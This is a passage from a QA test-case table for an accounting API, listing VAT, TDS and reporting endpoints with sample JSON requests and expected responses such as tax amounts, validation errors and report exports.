| TC-TAX-023 | VAT & Tax | Tax rate change mid-period â€” new rate applies after effective date | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000,"taxRate":15}],"date":"2026-06-20"} | 200, 15% VAT applied (VAT=150) |
| TC-TAX-024 | VAT & Tax | VAT input credit matching â€” purchase VAT matches supplier return | Owner/Admin token | 1. POST /api/tax/vat/input-credit/match {"billId":"BILL-001","supplierPan":"123456789","supplierVat":"987654321","period":"2026-06"} | 200, "match":true, input credit confirmed |
| TC-TAX-025 | VAT & Tax | VAT input credit â€” supplier not filed return | Owner/Admin token | 1. POST /api/tax/vat/input-credit/match {"billId":"BILL-001","supplierPan":"123456789","supplierVat":"987654321","period":"2026-06"} where supplier hasn't filed | 200, "match":false, warning "Supplier has not filed VAT return for period" |
| TC-TAX-026 | VAT & Tax | Reverse charge VAT (import of services) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-FOREIGN-001","items":[{"productId":"PROD-SVC-001","quantity":1,"rate":500000,"taxRate":13,"reverseCharge":true}],"date":"2026-06-27"} | 200, VAT=65000 under reverse charge, both input and output VAT recorded |
| TC-TAX-027 | VAT & Tax | Reverse charge â€” double entry validation | Owner/Admin token | 1. GET /api/accounting/journal-entries?reference=BILL-001&type=reverse_charge | 200, two entries exist: input VAT debit and output VAT credit, equal amounts |
| TC-TAX-028 | VAT & Tax | VAT on import (customs) | Owner/Admin token | 1. POST /api/purchases/import-bills {"customDuty":25000,"vatOnImport":84500,"products":[{"productId":"PROD-IMP-001","quantity":10,"rate":50000,"taxRate":13}],"date":"2026-06-27"} | 200, import bill with VAT on import calculated at 13% of (CIF + duty) |
| TC-TAX-029 | VAT & Tax | Composite VAT (5% on restaurant) | Owner/Admin token with restaurant business type | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-FOOD-001","quantity":2,"rate":500,"taxRate":5}],"date":"2026-06-27"} | 200, composite VAT at 5%, VAT=50, total=1050 |
| TC-TAX-030 | VAT & Tax | Penalty/late fee calculation â€” late VAT filing | Owner/Admin token | 1. POST /api/tax/vat/penalty {"period":"2026-06","filedDate":"2026-08-30","dueDate":"2026-07-25"} | 200, late fee calculated: 500 per day for delay days |
| TC-TAX-031 | VAT & Tax | Penalty â€” late payment interest | Owner/Admin token | 1. POST /api/tax/vat/penalty {"period":"2026-06","amountDue":50000,"paymentDate":"2026-08-30","dueDate":"2026-07-25"} | 200, interest at 15% p.a. on outstanding amount for delay period |
| TC-TAX-032 | VAT & Tax | Penalty â€” zero if filed on time | Owner/Admin token | 1. POST /api/tax/vat/penalty {"period":"2026-06","filedDate":"2026-07-20","dueDate":"2026-07-25"} | 200, penalty=0, "Filed within due date" |
| TC-TAX-033 | VAT & Tax | TDS rate configuration per vendor | Owner/Admin token | 1. POST /api/tax/tds/config {"vendorId":"VEND-001","section":"194I","rate":2.0,"natureOfPayment":"Rent"} | 200, TDS configured at 2% for rent payments to vendor |
| TC-TAX-034 | VAT & Tax | TDS at 10% for professional fees (194J) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-CONSULTANT-001","items":[{"productId":"PROD-CONSULT-001","quantity":1,"rate":200000,"tdsApplicable":true,"tdsSection":"194J","tdsRate":10}],"date":"2026-06-27"} | 200, TDS=20000, netPayable=180000 |
| TC-TAX-035 | VAT & Tax | TDS at 1% for contract payments (194C) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-CONTRACTOR-001","items":[{"productId":"PROD-CONTRACT-001","quantity":1,"rate":500000,"tdsApplicable":true,"tdsSection":"194C","tdsRate":1}],"date":"2026-06-27"} | 200, TDS=5000, netPayable=495000 |
| TC-TAX-036 | VAT & Tax | TDS at 7.5% for insurance commission (194D) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-INS-001","items":[{"productId":"PROD-COMM-001","quantity":1,"rate":100000,"tdsApplicable":true,"tdsSection":"194D","tdsRate":7.5}],"date":"2026-06-27"} | 200, TDS=7500, netPayable=92500 |
| TC-TAX-037 | VAT & Tax | TDS threshold check â€” below threshold no TDS | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-001","quantity":1,"rate":25000,"tdsApplicable":true,"tdsSection":"194C","tdsRate":1}],"date":"2026-06-27"} where threshold=30000 | 200, TDS=0, "Below TDS threshold" noted |
| TC-TAX-038 | VAT & Tax | TDS threshold check â€” above threshold TDS applied | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-001","quantity":1,"rate":35000,"tdsApplicable":true,"tdsSection":"194C","tdsRate":1}],"date":"2026-06-27"} | 200, TDS=350, applied since above 30000 threshold |
| TC-TAX-039 | VAT & Tax | VAT filing â€” submit return to tax authority | Owner/Admin token | 1. POST /api/tax/vat/file-return {"period":"2026-06","totalSales":500000,"outputVat":65000,"totalPurchases":300000,"inputVat":39000,"netPayable":26000,"fiscalYear":"2026"} | 200, return marked as "Filed", acknowledgment reference returned |
| TC-TAX-040 | VAT & Tax | VAT filing â€” revise already filed return | Owner/Admin token | 1. POST /api/tax/vat/file-return {"period":"2026-06","totalSales":520000,"outputVat":67600,"revisionReason":"Omitted invoice","originalFilingId":"VAT-2026-06-001"} | 200, return revised, revision history maintained |
| TC-TAX-041 | VAT & Tax | VAT filing â€” duplicate submission | Owner/Admin token | 1. POST /api/tax/vat/file-return {"period":"2026-06","totalSales":500000,"outputVat":65000} where same period already filed with no revision flag | 400, "VAT return for period 2026-06 already filed. Use revision for changes." |
| TC-TAX-042 | VAT & Tax | VAT on mixed supply (13% + 5% items) | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":2,"rate":1000,"taxRate":13},{"productId":"PROD-FOOD-001","quantity":1,"rate":500,"taxRate":5}],"date":"2026-06-27"} | 200, VAT1=260, VAT2=25, totalVAT=285, grandTotal=2785 |
| TC-TAX-043 | VAT & Tax | Tax report â€” export to CSV | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=monthly&fiscalYear=2026&month=06&export=csv | 200, CSV with VAT summary rows |
| TC-TAX-044 | VAT & Tax | Tax report â€” export to PDF | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=monthly&fiscalYear=2026&month=06&export=pdf | 200, PDF with VAT return form |
| TC-TAX-045 | VAT & Tax | Tax report â€” no transactions in period | Owner/Admin token | 1. GET /api/tax/reports?type=vat&period=monthly&fiscalYear=2026&month=07 (no entries) | 200, zero report, "No transactions for period" |
| TC-TAX-046 | VAT & Tax | TDS return generation (Form 26Q) | Owner/Admin token | 1. GET /api/tax/tds/return?fiscalYear=2026&quarter=1 | 200, TDS return with deductor details, deductee-wise amounts, payment challans |
| TC-TAX-047 | VAT & Tax | TDS return â€” quarterly consolidation | Owner/Admin token | 1. GET /api/tax/tds/return?fiscalYear=2026&quarter=2 | 200, consolidated TDS for Apr-Jun quarter |
| TC-TAX-048 | VAT & Tax | TDS payment challan generation | Owner/Admin token | 1. POST /api/tax/tds/payment-challan {"quarter":"Q1","fiscalYear":"2026","totalTds":50000,"paymentDate":"2026-07-15","bankAccount":"ACC-BNK-001"} | 200, challan generated with BSR code, challan serial, tender date |
| TC-TAX-049 | VAT & Tax | TDS payment â€” verify accounting entry | Owner/Admin token | 1. GET /api/accounting/journal-entries?reference=TDS-CHALLAN-001 | 200, TDS liability debited, bank credited |
| TC-TAX-050 | VAT & Tax | VAT registration number validation | Owner/Admin token | 1. POST /api/settings/workspace {"vatReg":"302937582"} with format check | 200, validated against Nepali VAT format (9 digits or PAN-based) |
| TC-TAX-051 | VAT & Tax | VAT registration â€” invalid format | Owner/Admin token | 1. POST /api/settings/workspace {"vatReg":"INVALID123"} | 400, "Invalid VAT registration number format" |
| TC-TAX-052 | VAT & Tax | PAN number validation | Owner/Admin token | 1. POST /api/settings/workspace {"pan":"123456789"} | 200, validated (9-digit PAN) |
| TC-TAX-053 | VAT & Tax | PAN â€” invalid format | Owner/Admin token | 1. POST /api/settings/workspace {"pan":"12345"} | 400, "Invalid PAN format. Must be 9 digits" |
| TC-TAX-054 | VAT & Tax | TDS on advance payment to vendor | Owner/Admin token | 1. POST /api/purchases/advance-payments {"vendorId":"VEND-001","amount":100000,"tdsApplicable":true,"tdsRate":2,"date":"2026-06-27"} | 200, TDS=2000 deducted on advance, net paid=98000 |
| TC-TAX-055 | VAT & Tax | TDS on advance â€” adjusted at final bill | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-001","quantity":1,"rate":100000,"taxRate":13}],"adjustAdvancePayments":[{"advanceId":"ADV-001","amount":98000,"tdsAlreadyDeducted":2000}],"date":"2026-06-30"} | 200, final bill TDS adjusted for already deducted amount |
| TC-TAX-056 | VAT & Tax | VAT on discount â€” VAT calculated after discount | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":10,"rate":1000,"taxRate":13,"discountRate":10}],"date":"2026-06-27"} | 200, line total=9000 (after 10% discount), VAT=1170 (13% of 9000) |
| TC-TAX-057 | VAT & Tax | VAT on discount â€” free item (100% discount) | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000,"taxRate":13,"discountRate":100}],"date":"2026-06-27"} | 200, line total=0, VAT=0, zero-rated free item |
| TC-TAX-058 | VAT & Tax | Tax rate configurable per product â€” create product with specific rate | Owner/Admin token | 1. POST /api/products {"name":"E-book","code":"PROD-EB-001","unit":"pcs","rate":1500,"taxRate":0,"taxType":"exempt","hsnCode":"49019900"} | 200, product created with 0% tax, exempt classification |
| TC-TAX-059 | VAT & Tax | Tax rate configurable per product â€” update product rate | Owner/Admin token | 1. PATCH /api/products/PROD-001 {"taxRate":15,"effectiveDate":"2026-07-01"} | 200, product tax rate updated with future effective date |
| TC-TAX-060 | VAT & Tax | HSN/SAC code validation | Owner/Admin token | 1. POST /api/products {"name":"Product","hsnCode":"1234"} | 400, "Invalid HSN code format. Must be 4, 6, or 8 digits" |
| TC-TAX-061 | VAT & Tax | VAT on round-off â€” small amount | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":89,"taxRate":13}],"date":"2026-06-27"} | 200, subtotal=89, VAT=11.57, grandTotal=100.57, rounded to nearest paisa |
| TC-TAX-062 | VAT & Tax | VAT on export â€” zero rated with documentary evidence | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-EXP-001","items":[{"productId":"PROD-EXP-001","quantity":100,"rate":500,"taxType":"zero_rated"}],"exportDeclaration":"EX-2026-001","portOfLoading":"Kolkata","destinationCountry":"India","date":"2026-06-27"} | 200, zero-rated export invoice with export details |
| TC-TAX-063 | VAT & Tax | VAT credit note â€” original invoice reference | Owner/Admin token | 1. POST /api/sales/credit-notes {"invoiceId":"INV-001","items":[{"productId":"PROD-001","quantity":2,"rate":1000,"taxRate":13}],"date":"2026-06-28"} | 200, credit note references INV-001, VAT adjustment recorded |
| TC-TAX-064 | VAT & Tax | VAT debit note â€” original bill reference | Owner/Admin token | 1. POST /api/purchases/debit-notes {"billId":"BILL-001","items":[{"productId":"PROD-002","quantity":1,"rate":2000,"taxRate":13}],"date":"2026-06-28"} | 200, debit note references BILL-001, VAT adjustment recorded |
| TC-TAX-065 | VAT & Tax | TDS certificate â€” vendor-wise annual summary | Owner/Admin token | 1. GET /api/tax/tds/certificate/annual?vendorId=VEND-001&fiscalYear=2026 | 200, Form 16A style certificate with all quarters, total TDS, PAN, TAN |
| TC-TAX-066 | VAT & Tax | TAN (Tax Deduction Account Number) validation | Owner/Admin token | 1. POST /api/settings/workspace {"tan":"KATM12345A"} | 200, TAN validated (4 letters + 5 numbers + 1 letter) |
| TC-TAX-067 | VAT & Tax | TAN â€” invalid format | Owner/Admin token | 1. POST /api/settings/workspace {"tan":"1234567890"} | 400, "Invalid TAN format. Must be alphanumeric" |
| TC-TAX-068 | VAT & Tax | VAT on free samples â€” deemed VAT | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":5,"rate":0,"taxRate":13,"type":"free_sample"}],"date":"2026-06-27"} | 200, deemed VAT calculated on market value of free samples |
| TC-TAX-069 | VAT & Tax | VAT on self-consumption | Owner/Admin token | 1. POST /api/stock/self-consumption {"productId":"PROD-001","quantity":2,"date":"2026-06-27"} | 200, self-consumption entry, VAT applicable on market value |
| TC-TAX-070 | VAT & Tax | VAT registration â€” update business type to composite | Owner/Admin token | 1. PATCH /api/settings/workspace {"businessType":"restaurant","compositeVat":true} | 200, composite VAT scheme enabled for restaurant |
| TC-TAX-071 | VAT & Tax | Reverse charge â€” service from foreign entity (royalty) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-FOREIGN-001","items":[{"productId":"PROD-SOFTWARE-001","quantity":1,"rate":1000000,"taxRate":13,"reverseCharge":true,"serviceType":"royalty"}],"date":"2026-06-27"} | 200, VAT=130000 under reverse charge, withholding tax also applied |
| TC-TAX-072 | VAT & Tax | Tax rate rounding â€” 13% of 77 = 10.01 | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":77,"taxRate":13}],"date":"2026-06-27"} | 200, VAT=10.01 (77*0.13=10.01), correct rounding |
| TC-TAX-073 | VAT & Tax | Tax rate rounding â€” 13% of 1 = 0.13 | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1,"taxRate":13}],"date":"2026-06-27"} | 200, VAT=0.13, minimum fractional VAT handled |
| TC-TAX-074 | VAT & Tax | TDS on rent â€” 194I higher rate when no PAN (206AA) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-RENT-001","quantity":1,"rate":100000,"tdsApplicable":true,"tdsSection":"194I","tdsRate":10,"vendorHasPan":false}],"date":"2026-06-27"} | 200, TDS=20000 (20% higher rate when no PAN, per 206AA) |
| TC-TAX-075 | VAT & Tax | TDS on rent â€” 194I at 10% (with PAN) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-RENT-001","quantity":1,"rate":100000,"tdsApplicable":true,"tdsSection":"194I","tdsRate":10,"vendorHasPan":true}],"date":"2026-06-27"} | 200, TDS=10000 (standard 10% rate) |
| TC-TAX-076 | VAT & Tax | VAT return â€” carry forward excess input credit | Owner/Admin token | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06 where input > output | 200, excess input credit of X amount carried to next period |
| TC-TAX-077 | VAT & Tax | VAT return â€” no carry forward for exempt supplies | Owner/Admin token | 1. GET /api/tax/vat/return?fiscalYear=2026&period=06 with exempt purchases | 200, input credit on exempt purchases not claimable, shown separately |
| TC-TAX-078 | VAT & Tax | VAT on assets purchase â€” input credit claim | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-ASSET-001","quantity":1,"rate":2000000,"taxRate":13,"assetPurchase":true}],"date":"2026-06-27"} | 200, input VAT=260000 claimable on capital goods |
| TC-TAX-079 | VAT & Tax | Tax liability report â€” monthly due summary | Owner/Admin token | 1. GET /api/tax/reports/liability?fiscalYear=2026&month=06 | 200, output VAT, input VAT, net payable, due date, payment status |
| TC-TAX-080 | VAT & Tax | TDS liability report | Owner/Admin token | 1. GET /api/tax/reports/tds-liability?fiscalYear=2026&quarter=1 | 200, TDS deducted, TDS deposited, balance payable, section-wise breakdown |
| TC-TAX-081 | VAT & Tax | VAT on composite supply (principal + accessory) | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-PRINCIPAL-001","quantity":1,"rate":5000,"taxRate":13},{"productId":"PROD-ACCESSORY-001","quantity":1,"rate":500,"taxRate":13,"isComposite":true}],"date":"2026-06-27"} | 200, principal and accessory both taxed at 13% |
| TC-TAX-082 | VAT & Tax | Tax exemption certificate â€” registered charitable org | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-CHARITY-001","items":[{"productId":"PROD-001","quantity":10,"rate":1000,"taxRate":13}],"exemptionCertificate":"EX-2026-CERT-001","date":"2026-06-27"} | 200, VAT exempted with certificate reference on invoice |
| TC-TAX-083 | VAT & Tax | Tax exemption â€” invalid certificate | Owner/Admin token | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000,"taxRate":13}],"exemptionCertificate":"INVALID-CERT","date":"2026-06-27"} | 400, "Invalid exemption certificate" |
| TC-TAX-084 | VAT & Tax | TDS on commission â€” 194H at 5% | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-AGENT-001","items":[{"productId":"PROD-COMM-001","quantity":1,"rate":100000,"tdsApplicable":true,"tdsSection":"194H","tdsRate":5}],"date":"2026-06-27"} | 200, TDS=5000, netPayable=95000 |
| TC-TAX-085 | VAT & Tax | TDS on interest â€” 194A at 10% | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-BANK-001","items":[{"productId":"PROD-INTEREST-001","quantity":1,"rate":50000,"tdsApplicable":true,"tdsSection":"194A","tdsRate":10}],"date":"2026-06-27"} | 200, TDS=5000, netPayable=45000 |
| TC-TAX-086 | VAT & Tax | VAT return reconciliation with GL | Owner/Admin token | 1. POST /api/tax/vat/reconcile {"period":"2026-06","fiscalYear":"2026"} | 200, VAT as per return matches VAT as per GL, or lists discrepancies |
| TC-TAX-087 | VAT & Tax | VAT return â€” discrepancy found | Owner/Admin token with GL having extra VAT entry | 1. POST /api/tax/vat/reconcile {"period":"2026-06","fiscalYear":"2026"} | 200, "discrepancy":true, "difference":amount, "gl_vat":X, "return_vat":Y |
| TC-TAX-088 | VAT & Tax | TDS return â€” mismatch between deducted and deposited | Owner/Admin token | 1. GET /api/tax/tds/return?fiscalYear=2026&quarter=1 where deducted != deposited | 200, warning "TDS deducted (X) does not match TDS deposited (Y)" |
| TC-TAX-089 | VAT & Tax | Input tax credit reversal on credit note | Owner/Admin token | 1. POST /api/purchases/debit-notes {"billId":"BILL-001","items":[{"productId":"PROD-002","quantity":1,"rate":2000,"taxRate":13}],"reason":"Return"} | 200, input VAT reversed: ITC reduced by 260 |
| TC-TAX-090 | VAT & Tax | Output tax reduction on sales credit note | Owner/Admin token | 1. POST /api/sales/credit-notes {"invoiceId":"INV-001","items":[{"productId":"PROD-001","quantity":2,"rate":1000,"taxRate":13}],"reason":"Return"} | 200, output VAT reduced by 260 |
| TC-TAX-091 | VAT & Tax | Tax configuration â€” enable/disable TDS at workspace level | Owner/Admin token | 1. PATCH /api/settings/tax {"tdsEnabled":true} | 200, TDS enabled globally for workspace |
| TC-TAX-092 | VAT & Tax | Tax configuration â€” disable TDS | Owner/Admin token | 1. PATCH /api/settings/tax {"tdsEnabled":false} | 200, TDS disabled, subsequent bills reject tdsApplicable flag |
| TC-TAX-093 | VAT & Tax | TDS disabled â€” bill with tdsApplicable rejected | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000}],"tdsApplicable":true} where workspace tdsEnabled=false | 400, "TDS is not enabled for this workspace" |
| TC-TAX-094 | VAT & Tax | Composite dealer â€” cannot charge VAT separately | Owner/Admin token with composite scheme | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000,"taxRate":13}],"date":"2026-06-27"} | 400, "Composite dealers cannot charge VAT separately. Use composite tax rate." |
| TC-TAX-095 | VAT & Tax | Composite dealer â€” composite tax on total bill | Owner/Admin token with composite scheme | 1. POST /api/sales/invoices {"customerId":"CUST-001","items":[{"productId":"PROD-001","quantity":1,"rate":1000}],"date":"2026-06-27","compositeTax":true} | 200, composite tax at preset rate on total bill |
| TC-TAX-096 | VAT & Tax | VAT on reverse charge â€” payment certificate | Owner/Admin token | 1. GET /api/tax/vat/reverse-charge-certificate?period=2026-06 | 200, certificate listing reverse charge transactions, VAT paid as recipient |
| TC-TAX-097 | VAT & Tax | TDS on e-commerce operator (194-O) | Owner/Admin token | 1. POST /api/purchases/bills {"vendorId":"VEND-SELLER-001","items":[{"productId":"PROD-ECOMM-001","quantity":1,"rate":100000,"tdsApplicable":true,"tdsSection":"194-O","tdsRate":1}],"date":"2026-06-27"} | 200, TDS=1000 (1% on gross sales) |
| TC-TAX-098 | VAT & Tax | Tax audit report | Owner/Admin token | 1. GET /api/tax/reports/audit?fiscalYear=2026 | 200, audit report listing all tax transactions, exemptions, TDS, VAT returns |
| TC-TAX-099 | VAT & Tax | Tax filing calendar â€” due dates | Owner/Admin token | 1. GET /api/tax/calendar?fiscalYear=2026 | 200, calendar with VAT/TDS filing due dates, status (pending/filed/missed) |
| TC-TAX-100 | VAT & Tax | Missed filing â€” status overdue | Owner/Admin token | 1. GET /api/tax/calendar?fiscalYear=2026 where period 06-2026 not filed after due date | 200, period flagged "Overdue", days overdue calculated |

---

## Reports â€” 150 Test Cases

| TC ID | Module | Description | Precondition | Test Steps | Expected Result |
|-------|--------|-------------|--------------|------------|-----------------|
| TC-RPT-001 | Reports | Generate Executive report | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026","period":"Q2"} | 200, Executive report generated, status "Ready", report ID returned |
| TC-RPT-002 | Reports | Generate Detailed report | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026","period":"06"} | 200, Detailed report generated, status "Ready" |
| TC-RPT-003 | Reports | Generate Minimal report | Owner/Admin token | 1. POST /api/reports/generate {"template":"Minimal","fiscalYear":"2026","period":"06"} | 200, Minimal report generated, status "Ready" |
| TC-RPT-004 | Reports | Generate Scheduled report | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","period":"06","schedule":"monthly"} | 200, Scheduled report created, status "Scheduled" |
| TC-RPT-005 | Reports | Scheduled report auto-execution at configured time | Owner/Admin token | 1. Scheduled report configured with cron "0 0 1 * *" (monthly). Wait for trigger or manually invoke POST /api/reports/scheduled/run | 200, report auto-executes on schedule, status changes to "Ready" |
| TC-RPT-006 | Reports | pf-advanced-reports disabled â€” Executive template rejected | Owner/Admin token with pf-advanced-reports disabled | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026"} | 403, "Executive and Detailed report templates require feature flag pf-advanced-reports" |
| TC-RPT-007 | Reports | pf-advanced-reports disabled â€” Detailed template rejected | Owner/Admin token with pf-advanced-reports disabled | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026"} | 403, "Executive and Detailed report templates require feature flag pf-advanced-reports" |
| TC-RPT-008 | Reports | pf-advanced-reports disabled â€” Scheduled template rejected | Owner/Admin token with pf-advanced-reports disabled | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"monthly"} | 403, "Scheduled report template requires feature flag pf-advanced-reports" |
| TC-RPT-009 | Reports | pf-advanced-reports enabled â€” Executive allowed | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Executive","fiscalYear":"2026"} | 200, Executive report generated successfully |
| TC-RPT-010 | Reports | pf-advanced-reports enabled â€” Detailed allowed | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Detailed","fiscalYear":"2026"} | 200, Detailed report generated successfully |
| TC-RPT-011 | Reports | pf-advanced-reports enabled â€” Scheduled allowed | Owner/Admin token with pf-advanced-reports enabled | 1. POST /api/reports/generate {"template":"Scheduled","fiscalYear":"2026","schedule":"monthly"} | 200, Scheduled report created |
| TC-RPT-012 | Reports | Report listing â€” filter by template | Owner/Admin token | 1. GET /api/reports?template=Executive&workspaceId=ws-001 | 200, list of Executive reports |
| TC-RPT-013 | Reports | Report listing â€” filter by status | Owner/Admin token | 1. GET /api/reports?status=Ready&workspaceId=ws-001 | 200, list of Ready reports |
| TC-RPT-014 | Reports | Report listing â€” filter by date range | Owner/Admin token | 1. GET /api/reports?startDate=2026-06-01&endDate=2026-06-30 | 200, reports generated in June 2026 |
| TC-RPT-015 | Reports | Report listing â€” all filters combined | Owner/Admin token | 1. GET /api/reports?template=Minimal&status=Ready&startDate=2026-06-01&endDate=2026-06-30 | 200, filtered Minimal + Ready reports in June |
| TC-RPT-016 | Reports | Report pagination | Owner/Admin token | 1. GET /api/reports?page=2&limit=10&workspaceId=ws-001 | 200, page 2 with 10 reports, total, totalPages in metadata |
| TC-RPT-017 | Reports | Materialized view refresh â€” single view | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh {"viewName":"mv_trial_balance"} | 200, view refreshed, "completed": true |
| TC-RPT-018 | Reports | Materialized view refresh â€” all views | Owner/Admin token | 1. POST /api/reports/materialized-views/refresh-all | 200, all materialized views refreshed, summary of each view |
| TC-RPT-019 | Reports | Materialized view listing | Owner/Admin token | 1. GET /api/reports/materialized-views | 200, list of all views with name, last refreshed, row count |
| TC-RPT-020 | Reports | Materialized view â€” stale data warning | Owner/Admin token | 1. GET /api/reports/materialized-views with data changed after last refresh | 200, view shows "stale": true, "lastRefreshed" timestamp |
| TC-RPT-021 | Reports | Report export to PDF | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=pdf | 200, Content-Type application/pdf, PDF downloaded |
| TC-RPT-022 | Reports | Report export to CSV | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=csv | 200, Content-Type text/csv, CSV downloaded with headers |
| TC-RPT-023 | Reports | Report export to Excel | Owner/Admin token | 1. GET /api/reports/{reportId}/export?format=xlsx | 200, Content-Type application/vnd.openxmlformats-officedocument.spreadsheetml.sheet |
| TC-RPT-024 | Reports | Financial snapshot generation | Owner/Admin token | 1. POST /api/reports/financial-snapshot {"fiscalYear":"2026","period":"06","date":"2026-06-30"} | 200, snapshot with P&L summary, balance sheet, key metrics |
| TC-RPT-025 | Reports | Aging report â€” Accounts Receivable | Owner/Admin token | 1. GET /api/reports/aging/ar?asOf=2026-06-30 | 200, customer-wise aging: current, 1-30, 31-60, 61-90, 90+ days |
| TC-RPT-026 | Reports | Aging report â€” AR totals | Owner/Admin token | 1. GET /api/reports/aging/ar?asOf=2026-06-30 | 200, total outstanding, total overdue, percentage overdue |
| TC-RPT-027 | Reports | Aging report â€” Accounts Payable | Owner/Admin token | 1. GET /api/reports/aging/ap?asOf=2026-06-30 | 200, vendor-wise aging, total payable |
| TC-RPT-028 | Reports | Aging report â€” export PDF | Owner/Admin token | 1. GET /api/reports/aging/ar/export?format=pdf&asOf=2026-06-30 | 200, PDF aging report |
| TC-RPT-029 | Reports | Aging report â€” export CSV | Owner/Admin token | 1. GET /api/reports/aging/ar/export?format=csv&asOf=2026-06-30 | 200, CSV aging report |
| TC-RPT-030 | Reports | Stock summary report | Owner/Admin token | 1. GET /api/reports/inventory/stock-summary?workspaceId=ws-001 | 200, product-wise stock, rate, value, reorder level |
| TC-RPT-031 | Reports | Stock summary â€” valuation total | Owner/Admin token | 1. GET /api/reports/inventory/stock-summary?workspaceId=ws-001 | 200, total inventory value displayed at bottom |
| TC-RPT-032 | Reports | Low stock report | Owner/Admin token | 1. GET /api/reports/inventory/low-stock?workspaceId=ws-001 | 200, products where stock <= reorder level, suggested PO quantity |
| TC-RPT-033 | Reports | Low stock â€” no low stock items | Owner/Admin token | 1. GET /api/reports/inventory/low-stock?workspaceId=ws-001 (all stock > reorder) | 200, "No low stock items found" |
| TC-RPT-034 | Reports | Low stock â€” export PDF | Owner/Admin token | 1. GET /api/reports/inventory/low-stock/export?format=pdf | 200, low stock PDF report |
| TC-RPT-035 | Reports | Sales by customer report | Owner/Admin token | 1. GET /api/reports/sales/by-customer?fiscalYear=2026 | 200, customer-wise sales totals, top customers sorted descending |
| TC-RPT-036 | Reports | Sales by customer â€” with date filter | Owner/Admin token | 1. GET /api/reports/sales/by-customer?startDate=2026-04-01&endDate=2026-06-30 | 200, Q2 sales by customer |
| TC-RPT-037 | Reports | Sales by customer â€” export CSV | Owner/Admin token | 1. GET /api/reports/sales/by-customer/export?format=csv&fiscalYear=2026 | 200, CSV with customer sales data |
| TC-RPT-038 | Reports | Sales by product report | Owner/Admin token | 1. GET /api/reports/sales/by-product?fiscalYear=2026 | 200, product-wise quantity sold, revenue, average price |
| TC-RPT-039 | Reports | Sales by product â€” top selling products | Owner/Admin token | 1. GET /api/reports/sales/by-product?fiscalYear=2026&sortBy=quantity&limit=10 | 200, top 10 selling products |
| TC-RPT-040 | Reports | Sales by product â€” export PDF | Owner/Admin token | 1. GET /api/reports/sales/by-product/export?format=pdf&fiscalYear=2026 | 200, PDF sales by product |
| TC-RPT-041 | Reports | Purchase by supplier report | Owner/Admin token | 1. GET /api/reports/purchases/by-supplier?fiscalYear=2026 | 200, supplier-wise purchase totals, sorted descending |
| TC-RPT-042 | Reports | Purchase by supplier â€” with date filter | Owner/Admin token | 1. GET /api/reports/purchases/by-supplier?startDate=2026-01-01&endDate=2026-06-30 | 200, H1 2026 purchases by supplier |
| TC-RPT-043 | Reports | Tax summary report | Owner/Admin token | 1. GET /api/reports/tax/summary?fiscalYear=2026 | 200, output VAT, input VAT, net VAT, TDS deducted, TDS deposited |
| TC-RPT-044 | Reports | Profit analysis report | Owner/Admin token | 1. GET /api/reports/financials/profit-analysis?fiscalYear=2026 | 200, gross profit, operating profit, net profit, margins, YoY comparison |
